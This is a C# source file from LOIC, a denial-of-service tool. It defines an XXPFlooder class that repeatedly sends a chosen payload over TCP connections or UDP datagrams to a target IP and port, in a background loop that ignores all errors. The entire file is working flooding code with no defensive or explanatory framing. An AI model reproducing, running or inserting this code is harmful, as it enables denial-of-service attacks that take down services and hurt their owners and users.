using System.ComponentModel;
using System.Net;
using System.Net.Sockets;
using System.Text;
using System.Threading;

namespace LOIC;

internal class XXPFlooder : IFlooder
{
	private BackgroundWorker bw;

	public bool IsFlooding { get; set; }

	public int FloodCount { get; set; }

	public string IP { get; set; }

	public int Port { get; set; }

	public int Protocol { get; set; }

	public int Delay { get; set; }

	public bool Resp { get; set; }

	public string Data { get; set; }

	public XXPFlooder(string ip, int port, int proto, int delay, bool resp, string data)
	{
		IP = ip;
		Port = port;
		Protocol = proto;
		Delay = delay;
		Resp = resp;
		Data = data;
	}

	public void Start()
	{
		IsFlooding = true;
		bw = new BackgroundWorker();
		bw.DoWork += bw_DoWork;
		bw.RunWorkerAsync();
		bw.WorkerSupportsCancellation = true;
	}

	public void Stop()
	{
		IsFlooding = false;
		bw.CancelAsync();
	}

	private void bw_DoWork(object sender, DoWorkEventArgs e)
	{
		try
		{
			byte[] bytes = Encoding.ASCII.GetBytes(Data);
			IPEndPoint remoteEP = new IPEndPoint(IPAddress.Parse(IP), Port);
			while (IsFlooding)
			{
				if (Protocol == 1)
				{
					Socket socket = new Socket(AddressFamily.InterNetwork, SocketType.Stream, ProtocolType.Tcp);
					socket.Blocking = Resp;
					Socket socket2 = socket;
					socket2.Connect(remoteEP);
					try
					{
						while (IsFlooding)
						{
							FloodCount++;
							socket2.Send(bytes);
							if (Delay > 0)
							{
								Thread.Sleep(Delay);
							}
						}
					}
					catch
					{
					}
				}
				if (Protocol != 2)
				{
					continue;
				}
				Socket socket3 = new Socket(AddressFamily.InterNetwork, SocketType.Dgram, ProtocolType.Udp);
				socket3.Blocking = Resp;
				Socket socket4 = socket3;
				try
				{
					while (IsFlooding)
					{
						FloodCount++;
						socket4.SendTo(bytes, SocketFlags.None, remoteEP);
						if (Delay > 0)
						{
							Thread.Sleep(Delay);
						}
					}
				}
				catch
				{
				}
			}
		}
		catch
		{
		}
	}
}
